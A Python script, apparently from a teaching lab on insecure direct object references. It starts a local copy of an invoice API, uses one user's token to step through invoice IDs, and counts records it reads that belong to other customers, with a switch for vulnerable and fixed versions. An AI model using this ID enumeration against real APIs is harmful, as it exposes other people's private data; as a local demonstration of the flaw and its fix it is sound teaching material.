"""Log in as Sadia and count upwards. Starts its own copy of the API."""
import json
import sys
import threading
import urllib.error
import urllib.request

import app


def ask(port, invoice_id, token="token-sadia"):
    request = urllib.request.Request(
        f"http://127.0.0.1:{port}/invoices/{invoice_id}", headers={"Authorization": f"Bearer {token}"})
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            return response.status, json.load(response)
    except urllib.error.HTTPError as error:
        with error:
            return error.code, json.load(error)


def attack(find, show=print):
    server = app.make_server(find)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    stolen = 0
    try:
        for invoice_id in (1001, 1002, 1003):
            status, data = ask(server.server_port, invoice_id)
            show(f"{invoice_id} -> {status} {json.dumps(data)}")
            stolen += status == 200 and data["customer"] != "sadia"
    finally:
        server.shutdown()
        server.server_close()
    show(f"Read {stolen} invoices that belong to someone else")
    return stolen


if __name__ == "__main__":
    versions = {"vulnerable": app.find_vulnerable, "fixed": app.find_fixed}
    if len(sys.argv) != 2 or sys.argv[1] not in versions:
        raise SystemExit("Use: python3 attack.py vulnerable   or   python3 attack.py fixed")
    attack(versions[sys.argv[1]])
